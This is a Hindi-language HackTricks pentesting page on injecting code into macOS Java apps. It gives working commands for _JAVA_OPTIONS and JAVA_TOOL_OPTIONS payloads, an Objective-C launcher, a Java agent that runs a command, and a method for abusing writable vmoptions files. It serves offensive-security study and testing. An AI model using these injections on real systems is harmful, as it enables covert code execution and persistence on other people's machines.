# <span class="translation-source-anchor" id="macos-java-applications-injection"></span>macOS Java एप्लिकेशन इंजेक्शन

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="enumeration"></span>गणना

अपने सिस्टम में इंस्टॉल किए गए Java एप्लिकेशन खोजें। देखा गया है कि **Info.plist** में मौजूद Java ऐप्स में कुछ Java पैरामीटर होंगे जिनमें **`java.`** स्ट्रिंग शामिल है, इसलिए आप इसे खोज सकते हैं:

```bash
# Search only in /Applications folder
sudo find /Applications -name 'Info.plist' -exec grep -l "java\." {} \; 2>/dev/null

# Full search
sudo find / -name 'Info.plist' -exec grep -l "java\." {} \; 2>/dev/null
```

## \_JAVA_OPTIONS

जब कोई Java एप्लिकेशन शुरू होता है, तो मनमाने Java VM पैरामीटर इंजेक्ट करने के लिए पर्यावरण चर **`_JAVA_OPTIONS`** का उपयोग किया जा सकता है।<sup>[[1]](#references)</sup>

Java लॉन्च स्टैक अलग-अलग स्कोप वाले दो बेहतर परिभाषित चरों को भी पहचानता है:

- VM बनाते समय `JAVA_TOOL_OPTIONS` पढ़ा जाता है। इसमें कुछ एम्बेडेड लॉन्च पाथ भी शामिल हैं जो `java` लॉन्चर से होकर नहीं गुजरते। इससे `-javaagent`, `-agentlib`, या `-agentpath` जैसे इंस्ट्रूमेंटेशन विकल्प इंजेक्ट किए जा सकते हैं।<sup>[[4]](#references)</sup>
- `JDK_JAVA_OPTIONS` को `java` लॉन्चर अपनी कमांड लाइन के आगे जोड़ता है। मुख्य क्लास चुनने या लॉन्चर को समाप्त करने वाले विकल्प प्रतिबंधित हैं, लेकिन `-javaagent` स्वीकार किया जाता है।<sup>[[5]](#references)</sup>

यदि हमलावर संगत और पढ़ने योग्य एजेंट भी दे सकता है, तो इन तीनों चरों को JVM कोड-निष्पादन नियंत्रण के रूप में समझना चाहिए। `_JAVA_OPTIONS` HotSpot का कार्यान्वयन-विशिष्ट विवरण है, इसलिए इसे सटीक वेंडर और संस्करण के अनुसार सत्यापित करें; पोर्टेबल परीक्षण के लिए `JAVA_TOOL_OPTIONS` या `JDK_JAVA_OPTIONS` बेहतर हैं।

```bash
# Write your payload in a script called /tmp/payload.sh
export _JAVA_OPTIONS='-Xms2m -Xmx5m -XX:OnOutOfMemoryError="/tmp/payload.sh"'
"/Applications/Burp Suite Professional.app/Contents/MacOS/JavaApplicationStub"
```

इसे मौजूदा टर्मिनल की चाइल्ड प्रोसेस के रूप में नहीं, बल्कि एक नई प्रोसेस के रूप में चलाने के लिए आप यह इस्तेमाल कर सकते हैं:

```objectivec
#import <Foundation/Foundation.h>
// clang -fobjc-arc -framework Foundation invoker.m -o invoker

int main(int argc, const char * argv[]) {
    @autoreleasepool {
        // Specify the file path and content
        NSString *filePath = @"/tmp/payload.sh";
        NSString *content = @"#!/bin/bash\n/Applications/iTerm.app/Contents/MacOS/iTerm2";

        NSError *error = nil;

        // Write content to the file
        BOOL success = [content writeToFile:filePath
                                 atomically:YES
                                   encoding:NSUTF8StringEncoding
                                      error:&error];

        if (!success) {
            NSLog(@"Error writing file at %@\n%@", filePath, [error localizedDescription]);
            return 1;
        }

        NSLog(@"File written successfully to %@", filePath);

        // Create a new task
        NSTask *task = [[NSTask alloc] init];

        /// Set the task's launch path to use the 'open' command
        [task setLaunchPath:@"/usr/bin/open"];

        // Arguments for the 'open' command, specifying the path to Android Studio
        [task setArguments:@[@"/Applications/Android Studio.app"]];

        // Define custom environment variables
        NSDictionary *customEnvironment = @{
            @"_JAVA_OPTIONS": @"-Xms2m -Xmx5m -XX:OnOutOfMemoryError=/tmp/payload.sh"
        };

        // Get the current environment and merge it with custom variables
        NSMutableDictionary *environment = [NSMutableDictionary dictionaryWithDictionary:[[NSProcessInfo processInfo] environment]];
        [environment addEntriesFromDictionary:customEnvironment];

        // Set the task's environment
        [task setEnvironment:environment];

        // Launch the task
        [task launch];
    }
    return 0;
}
```

हालाँकि, इस तरीके से चलाए गए एप्लिकेशन में एक त्रुटि आती है। इससे अधिक गुप्त विकल्प है Java एजेंट बनाना और `-javaagent` का उपयोग करना:<sup>[[2]](#references)</sup>

```bash
export _JAVA_OPTIONS='-javaagent:/tmp/Agent.jar'
"/Applications/Burp Suite Professional.app/Contents/MacOS/JavaApplicationStub"

# Or

open --env "_JAVA_OPTIONS='-javaagent:/tmp/Agent.jar'" -a "Burp Suite Professional"

# The same agent with the standardized VM initialization variable:
JAVA_TOOL_OPTIONS='-javaagent:/tmp/Agent.jar' java -jar /path/to/application.jar

# Or through the JDK java launcher:
JDK_JAVA_OPTIONS='-javaagent:/tmp/Agent.jar' java -jar /path/to/application.jar
```

> [!CAUTION]
> एप्लिकेशन से **अलग Java संस्करण** का उपयोग करके एजेंट बनाने से एजेंट और एप्लिकेशन, दोनों क्रैश हो सकते हैं।

एजेंट यहाँ हो सकता है:

```java:Agent.java
import java.io.*;
import java.lang.instrument.*;

public class Agent {
  public static void premain(String args, Instrumentation inst) {
    try {
      String[] commands = new String[] { "/usr/bin/open", "-a", "Calculator" };
      Runtime.getRuntime().exec(commands);
    }
    catch (Exception err) {
      err.printStackTrace();
    }
  }
}
```

एजेंट को कंपाइल करने के लिए यह चलाएँ:

```bash
javac Agent.java # Create Agent.class
jar cvfm Agent.jar manifest.txt Agent.class # Create Agent.jar
```

`manifest.txt` के साथ:

```
Premain-Class: Agent
Agent-Class: Agent
Can-Redefine-Classes: true
Can-Retransform-Classes: true
```

फिर पर्यावरण चर एक्सपोर्ट करें और Java एप्लिकेशन इस तरह चलाएँ:

```bash
export _JAVA_OPTIONS='-javaagent:/tmp/j/Agent.jar'
"/Applications/Burp Suite Professional.app/Contents/MacOS/JavaApplicationStub"

# Or

open --env "_JAVA_OPTIONS='-javaagent:/tmp/Agent.jar'" -a "Burp Suite Professional"
```

## <span class="translation-source-anchor" id="vmoptions-file"></span>vmoptions फ़ाइल

Java चलाए जाने पर यह फ़ाइल **Java पैरामीटर** निर्दिष्ट करने की सुविधा देती है। Java पैरामीटर बदलने और **प्रोसेस से मनमाने कमांड निष्पादित करवाने** के लिए आप पिछली कुछ तकनीकों का उपयोग कर सकते हैं।\
इसके अलावा, यह फ़ाइल `include` निर्देश के साथ **अन्य फ़ाइलें शामिल** भी कर सकती है, इसलिए आप शामिल की गई फ़ाइल को भी बदल सकते हैं।

इतना ही नहीं, कुछ Java ऐप्स **एक से अधिक `vmoptions`** फ़ाइलें लोड करेंगे।

Android Studio जैसे कुछ एप्लिकेशन अपने **आउटपुट में बताते हैं कि वे इन फ़ाइलों को कहाँ खोजते हैं** :<sup>[[3]](#references)</sup>

```bash
/Applications/Android\ Studio.app/Contents/MacOS/studio 2>&1 | grep vmoptions

2023-12-13 19:53:23.920 studio[74913:581359] fullFileName is: /Applications/Android Studio.app/Contents/bin/studio.vmoptions
2023-12-13 19:53:23.920 studio[74913:581359] fullFileName exists: /Applications/Android Studio.app/Contents/bin/studio.vmoptions
2023-12-13 19:53:23.920 studio[74913:581359] parseVMOptions: /Applications/Android Studio.app/Contents/bin/studio.vmoptions
2023-12-13 19:53:23.921 studio[74913:581359] parseVMOptions: /Applications/Android Studio.app.vmoptions
2023-12-13 19:53:23.922 studio[74913:581359] parseVMOptions: /Users/carlospolop/Library/Application Support/Google/AndroidStudio2022.3/studio.vmoptions
2023-12-13 19:53:23.923 studio[74913:581359] parseVMOptions: platform=20 user=1 file=/Users/carlospolop/Library/Application Support/Google/AndroidStudio2022.3/studio.vmoptions
```

अगर वे ऐसा नहीं करते हैं, तो आप इसे इस तरह जाँच सकते हैं:

```bash
# Monitor
sudo eslogger lookup | grep vmoption # Give FDA to the Terminal

# Launch the Java app
/Applications/Android\ Studio.app/Contents/MacOS/studio
```

ध्यान दें कि इस उदाहरण में Android Studio **`/Applications/Android Studio.app.vmoptions`** लोड करने की कोशिश करता है—ऐसी जगह जहाँ **`admin` समूह** के किसी भी उपयोगकर्ता को लिखने की अनुमति है।

## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [OpenJDK — `_JAVA_OPTIONS` की `arguments.cpp` में पार्सिंग](https://cr.openjdk.org/~never/bsd_headers/src/share/vm/runtime/arguments.cpp.html)
- [2] [Oracle Java — `java.lang.instrument` पैकेज विनिर्देश](https://docs.oracle.com/javase/8/docs/api/java/lang/instrument/package-summary.html)
- [3] [JetBrains — JVM विकल्प और प्लेटफ़ॉर्म प्रॉपर्टीज़ कॉन्फ़िगर करना](https://intellij-support.jetbrains.com/hc/en-us/articles/206544869-Configuring-JVM-options-and-platform-properties)
- [4] [Oracle Java — `JAVA_TOOL_OPTIONS`](https://docs.oracle.com/javase/8/docs/technotes/guides/troubleshoot/envvars002.html)
- [5] [`java` लॉन्चर — `JDK_JAVA_OPTIONS`](https://docs.oracle.com/en/java/javase/25/docs/specs/man/java.html#using-the-jdk_java_options-launcher-environment-variable)

{{#include ../../../banners/hacktricks-training.md}}
